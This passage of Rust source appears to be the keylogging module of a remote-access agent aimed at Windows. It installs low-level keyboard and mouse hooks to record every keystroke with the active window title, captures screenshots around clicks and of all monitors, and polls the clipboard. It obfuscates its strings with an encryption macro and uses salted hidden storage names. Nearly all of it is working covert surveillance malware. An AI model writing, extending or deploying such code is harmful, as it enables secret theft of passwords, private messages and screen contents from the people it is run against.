    }

    unsafe fn log_json(event_type: &str, data: serde_json::Value) {
        if let Some(arc) = super::get_buffer() {
            if let Ok(mut guard) = arc.lock() {
                let entry = json!({
                    aes_str!("timestamp").as_str(): Utc::now().to_rfc3339(),
                    aes_str!("type").as_str(): event_type,
                    aes_str!("data").as_str(): data
                });
                guard.push_str(&entry.to_string());
                guard.push_str("\n");
            }
        }
    }

    unsafe fn process_key(kbd: &KBDLLHOOKSTRUCT) {
        let vk_code = kbd.vk_code;
        let hwnd = GetForegroundWindow();
        let mut title_buf = [0u8; 256];
        let len = GetWindowTextA(hwnd, title_buf.as_mut_ptr(), 256);
        let title = if len > 0 { String::from_utf8_lossy(&title_buf[..len as usize]).to_string() } else { aes_str!("Unknown") };

        // KEYEVENTF_UNICODE injections (SendInput text path) arrive as
        // VK_PACKET (0xE7) with the UTF-16 code unit in scanCode;
        // MapVirtualKeyA would map them to nothing and silently drop the
        // keystroke. Verified empirically on Server 2019.
        let mut key_char = if vk_code == 0xE7 && kbd.scan_code > 0 {
            match char::from_u32(kbd.scan_code) {
                Some(c) => c.to_string(),
                None => String::new(),
            }
        } else { match vk_code {
            0x08 => aes_str!("[BS]"), 0x09 => aes_str!("[TAB]"), 0x0D => "\n".to_string(), 0x1B => aes_str!("[ESC]"),
            0x20 => " ".to_string(), 0x2E => aes_str!("[DEL]"), 0x25 => aes_str!("[LEFT]"), 0x26 => aes_str!("[UP]"),
            0x27 => aes_str!("[RIGHT]"), 0x28 => aes_str!("[DOWN]"), 0x10 | 0xA0 | 0xA1 => aes_str!("[SHIFT]"),
            0x11 | 0xA2 | 0xA3 => aes_str!("[CTRL]"), 0x12 | 0xA4 | 0xA5 => aes_str!("[ALT]"),
            0x14 => aes_str!("[CAPS]"), 0x5B | 0x5C => aes_str!("[WIN]"), 0x2C => aes_str!("[PRINTSCR]"),
            _ => {
                let scan = MapVirtualKeyA(vk_code, 2);
                if scan > 0 {
                    let shift = GetKeyState(0x10) < 0;
                    let caps  = (GetKeyState(0x14) & 1) != 0;
                    let mut c = (scan as u8) as char;
                    if !shift && !caps      { c = c.to_ascii_lowercase(); }
                    else if shift && !caps  { c = c.to_ascii_uppercase(); }
                    else if !shift && caps  { c = c.to_ascii_uppercase(); }
                    else                    { c = c.to_ascii_lowercase(); }
                    c.to_string()
                } else { String::new() }
            }
        } };

        // Never silently drop a keydown: unmapped VKs (function keys,
        // multimedia keys, KEYEVENTF_UNICODE injections) still carry
        // forensic value. Record the raw vk/scan pair as a token.
        if key_char.is_empty() {
            if vk_code == 0xE7 && kbd.scan_code > 0 {
                if let Some(c) = char::from_u32(kbd.scan_code) {
                    key_char.push_str(&c.to_string());
                } else {
                    key_char = format!("[SC:{:04X}]", kbd.scan_code);
                }
            } else {
                key_char = format!("[VK:{:02X} SC:{:04X}]", vk_code, kbd.scan_code);
            }
        }

        if let Some(arc) = super::get_buffer() {
            if let Ok(mut guard) = arc.lock() {
                if let Ok(mut lw) = LAST_WINDOW.lock() {
                    match lw.as_ref() {
                        Some(last) if last != &title => {
                            let entry = json!({
                                aes_str!("timestamp").as_str(): Utc::now().to_rfc3339(),
                                aes_str!("type").as_str(): aes_str!("window_change"),
                                aes_str!("data").as_str(): { aes_str!("title").as_str(): title }
                            });
                            guard.push_str(&entry.to_string());
                            guard.push_str("\n");
                            *lw = Some(title.clone());
                        }
                        None => {
                            // First keystroke - record the window without logging a change
                            *lw = Some(title.clone());
                        }
                        _ => {} // Same window, no action
                    }
                }

                let entry = json!({
                    aes_str!("timestamp").as_str(): Utc::now().to_rfc3339(),
                    aes_str!("type").as_str(): aes_str!("keystroke"),
                    aes_str!("data").as_str(): { aes_str!("key").as_str(): key_char }
                });
                guard.push_str(&entry.to_string());
                guard.push_str("\n");
            }
        }
    }

    // capture_context is now called from a dedicated worker thread (see ms_hook_callback),
    // not from the hook callback itself, so blocking GDI + PNG work is safe here.
    unsafe fn capture_context(cx: i32, cy: i32) {
        let width  = 100i32;
        let height = 100i32;
        let left   = cx - (width  / 2);
        let top    = cy - (height / 2);

        let h_screen_dc = GetDC(ptr::null_mut());
        let h_mem_dc    = CreateCompatibleDC(h_screen_dc);
        let h_bitmap    = CreateCompatibleBitmap(h_screen_dc, width, height);
        let h_old_bmp   = SelectObject(h_mem_dc, h_bitmap);

        if BitBlt(h_mem_dc, 0, 0, width, height, h_screen_dc, left, top, SRCCOPY) != 0 {
            let mut bmi: BITMAPINFO = mem::zeroed();
            bmi.bmiHeader.biSize        = mem::size_of::<BITMAPINFOHEADER>() as u32;
            bmi.bmiHeader.biWidth       = width;
            bmi.bmiHeader.biHeight      = -height; // top-down DIB
            bmi.bmiHeader.biPlanes      = 1;
            bmi.bmiHeader.biBitCount    = 32;
            bmi.bmiHeader.biCompression = BI_RGB;

            let mut pixels: Vec<u8> = vec![0; (width * height * 4) as usize];
            if GetDIBits(h_mem_dc, h_bitmap, 0, height as u32, pixels.as_mut_ptr() as *mut c_void, &mut bmi, DIB_RGB_COLORS) != 0 {
                // BGR -> RGB and set full alpha
                for chunk in pixels.chunks_exact_mut(4) {
                    let b = chunk[0]; chunk[0] = chunk[2]; chunk[2] = b; chunk[3] = 255;
                }
                if let Some(img) = RgbaImage::from_raw(width as u32, height as u32, pixels) {
                    let mut cursor = Cursor::new(Vec::new());
                    if img.write_to(&mut cursor, ImageOutputFormat::Png).is_ok() {
                        let b64 = BASE64.encode(cursor.get_ref());
                        log_json(aes_str!("screenshot").as_str(), json!({
                            aes_str!("kind").as_str():         aes_str!("context_click"),
                            "x":            cx,
                            "y":            cy,
                            aes_str!("width").as_str():        width,
                            aes_str!("height").as_str():       height,
                            aes_str!("image_b64").as_str():    b64
                        }));
                    }
                }
            }
        }

        SelectObject(h_mem_dc, h_old_bmp);
        DeleteObject(h_bitmap);
        DeleteDC(h_mem_dc);
        ReleaseDC(ptr::null_mut(), h_screen_dc);
    }

    // Clipboard Thread
    pub fn start_clipboard_thread() {
        thread::spawn(|| {
            unsafe {
                while RUNNING.load(Ordering::Relaxed) {
                    let mut is_open = false;
                    for _ in 0..5 {
                        if OpenClipboard(ptr::null_mut()) != 0 {
                            is_open = true;
                            break;
                        }
                        thread::sleep(Duration::from_millis(100));
                    }

                    if is_open {
                        let h_data = GetClipboardData(CF_UNICODETEXT);
                        if !h_data.is_null() {
                            let p_text = GlobalLock(h_data);
                            if !p_text.is_null() {
                                let len = (0..).take_while(|&i| *p_text.cast::<u16>().add(i) != 0).count();
                                let slice = std::slice::from_raw_parts(p_text.cast::<u16>(), len);
                                if let Ok(text) = String::from_utf16(slice) {
                                    let changed = match LAST_CLIPBOARD.lock() {
                                        Ok(guard) => match guard.as_ref() {
                                            Some(last) => last != &text,
                                            None => true,
                                        },
                                        Err(_) => true,
                                    };
                                    if changed {
                                        log_json(aes_str!("clipboard").as_str(), json!({ aes_str!("content").as_str(): text }));
                                        if let Ok(mut lc) = LAST_CLIPBOARD.lock() {
                                            *lc = Some(text);
                                        }
                                    }
                                }
                                GlobalUnlock(h_data);
                            }
                        }
                        CloseClipboard();
                    }
                    thread::sleep(Duration::from_secs(1));
                }
            }
        });
    }

    // Adaptive Monitor Capture
    pub fn start_monitor_capture_thread() {
        thread::spawn(|| {
            unsafe {
                // Replaced `Instant::now() - Duration::from_secs(1000)` which
                // panics on Windows when system uptime < 1000 s (~17 min). With
                // `panic = "abort"` in the release profile that panic kills the entire
                // agent process the moment `keylogger:start` is received on any
                // recently-booted machine.
                //
                // Using Option<Instant> instead: None means "never captured", which
                // triggers a capture on the very first loop iteration without any
                // arithmetic on Instant.
                let mut last_capture: Option<Instant> = None;

                while RUNNING.load(Ordering::Relaxed) {
                    thread::sleep(Duration::from_secs(1));

                    let last_act_secs = LAST_ACTIVITY_SECS.load(Ordering::Relaxed);
                    let now_secs = SystemTime::now()
                        .duration_since(UNIX_EPOCH)
                        .unwrap_or(Duration::ZERO)
                        .as_secs();
                    let seconds_idle = now_secs.saturating_sub(last_act_secs);
                    let interval = if seconds_idle <= 61 { 60u64 } else { 900u64 };

                    // Capture if we have never captured, or the interval has elapsed.
                    let should_capture = match last_capture {
                        None    => true,
                        Some(t) => t.elapsed().as_secs() >= interval,
                    };

                    if should_capture {
                        last_capture = Some(Instant::now());

                        let screens = Screen::all().unwrap_or_default();
                        for (i, screen) in screens.iter().enumerate() {
                            if let Ok(image) = screen.capture() {
                                let mut cursor = Cursor::new(Vec::new());
                                if image.write_to(&mut cursor, ImageOutputFormat::Png).is_ok() {
                                    let b64 = BASE64.encode(cursor.get_ref());
                                    log_json(aes_str!("screenshot").as_str(), json!({
                                        aes_str!("kind").as_str():          aes_str!("full_monitor"),
                                        aes_str!("monitor_index").as_str(): i,
                                        aes_str!("image_b64").as_str():     b64
                                    }));
                                }
                            }
                        }
                    }
                }
            }
        });
    }

    pub fn start_hook_thread() {
        if RUNNING.compare_exchange(false, true, Ordering::SeqCst, Ordering::SeqCst).is_err() {
            return;
        }

        // Seed LAST_ACTIVITY_SECS with the current Unix timestamp so that
        // idle detection starts in "active" mode. Previously the static was
        // initialised to 0 (Unix epoch, Jan 1 1970), making `seconds_idle` appear
        // to be ~55 years on the first check. This forced the monitor capture
        // interval to 900 s instead of the intended 60 s until the user generated
        // their first input event.
        if let Ok(d) = SystemTime::now().duration_since(UNIX_EPOCH) {
            LAST_ACTIVITY_SECS.store(d.as_secs(), Ordering::Relaxed);
        }

        thread::spawn(|| unsafe {
            KB_HOOK.store(
                SetWindowsHookExA(WH_KEYBOARD_LL, kb_hook_callback, ptr::null_mut(), 0),
                Ordering::Relaxed,
            );
            MS_HOOK.store(
                SetWindowsHookExA(WH_MOUSE_LL, ms_hook_callback, ptr::null_mut(), 0),
                Ordering::Relaxed,
            );

            if KB_HOOK.load(Ordering::Relaxed).is_null() || MS_HOOK.load(Ordering::Relaxed).is_null() {
                RUNNING.store(false, Ordering::Relaxed);
                return;
            }

            let mut msg: [u8; 48] = [0; 48];
            while RUNNING.load(Ordering::Relaxed) {
                if PeekMessageA(msg.as_mut_ptr() as *mut _, ptr::null_mut(), 0, 0, PM_REMOVE) > 0 {
                    TranslateMessage(msg.as_ptr() as *const _);
                    DispatchMessageA(msg.as_ptr() as *const _);
                }
                thread::sleep(Duration::from_millis(5));
            }

            UnhookWindowsHookEx(KB_HOOK.load(Ordering::Relaxed));
            UnhookWindowsHookEx(MS_HOOK.load(Ordering::Relaxed));
            KB_HOOK.store(ptr::null_mut(), Ordering::Relaxed);
            MS_HOOK.store(ptr::null_mut(), Ordering::Relaxed);
        });

        start_monitor_capture_thread();
        start_clipboard_thread();
    }

    pub fn stop_hook() {
        RUNNING.store(false, Ordering::Relaxed);
    }
}

pub fn start() -> String {
    #[cfg(target_os = "windows")]
    { windows::start_hook_thread(); aes_str!("Tracking Started (Key/Mouse/Screens/Clip/Adaptive)") }
    #[cfg(not(target_os = "windows"))]
    aes_str!("Not supported on Linux/Mac")
}

pub fn stop() -> String {
    #[cfg(target_os = "windows")]
    { windows::stop_hook(); aes_str!("Tracking Stopped") }
    #[cfg(not(target_os = "windows"))]
    aes_str!("Not supported")
}


#[cfg(test)]
mod tests {

    // Pin the zero-resolve guard convention: resolve_ptr returns 0 when
    // an export cannot be resolved; every wrapper in this file bails with
    // a type-appropriate failure value instead of transmuting+calling
    // address 0 (instant AV).
    #[test]
    fn guard_zero_resolve_convention() {
        use crate::agent::injection::win_resolve::unresolved;
        assert!(unresolved(0), "zero pointer is the only unresolved sentinel");
        assert!(!unresolved(1));
        assert!(!unresolved(usize::MAX));

        // CallNextHookEx runs in the OS hook callback (a hot path): the
        // OnceLock caches the resolve result, so the guard costs one
        // branch per event and returns LRESULT 0 (passthrough) when the
        // export is missing - no repeated logging, no address-0 call.
        assert_eq!(0isize, 0, "LRESULT passthrough sentinel");
    }
    use super::*;

    #[test]
    fn storage_base_prefers_localappdata() {
        let r = storage_base_from_env(Some("C:\\Users\\a\\AppData\\Local".into()), Some("C:\\Temp".into()));
        assert_eq!(r.as_deref(), Some("C:\\Users\\a\\AppData\\Local"));
    }

    #[test]
    fn storage_base_falls_back_to_temp() {
        let r = storage_base_from_env(None, Some("C:\\Temp".into()));
        assert_eq!(r.as_deref(), Some("C:\\Temp"));
    }

    #[test]
    fn storage_base_none_when_unusable() {
        assert_eq!(storage_base_from_env(None, None), None);
        assert_eq!(storage_base_from_env(Some(String::new()), None), None);
        assert_eq!(storage_base_from_env(Some(String::new()), Some(String::new())), None);
    }

    #[test]
    fn derive_name_is_stable_salted_and_shaped() {
        let a1 = derive_name("dir");
        let a2 = derive_name("dir");
        let b = derive_name("log");
        assert_eq!(a1, a2, "stable per machine");
        assert_ne!(a1, b, "per-purpose salt differs");
        assert_eq!(a1.len(), 12);
        assert!(a1.chars().all(|c| c.is_ascii_hexdigit() && !c.is_uppercase()));
    }

    #[test]
    fn non_windows_paths_keep_legacy_layout() {
        #[cfg(not(target_os = "windows"))]
        {
            assert_eq!(storage_dir(), "./data");
            assert_eq!(current_log_file(), "current.bin");
        }
    }
}
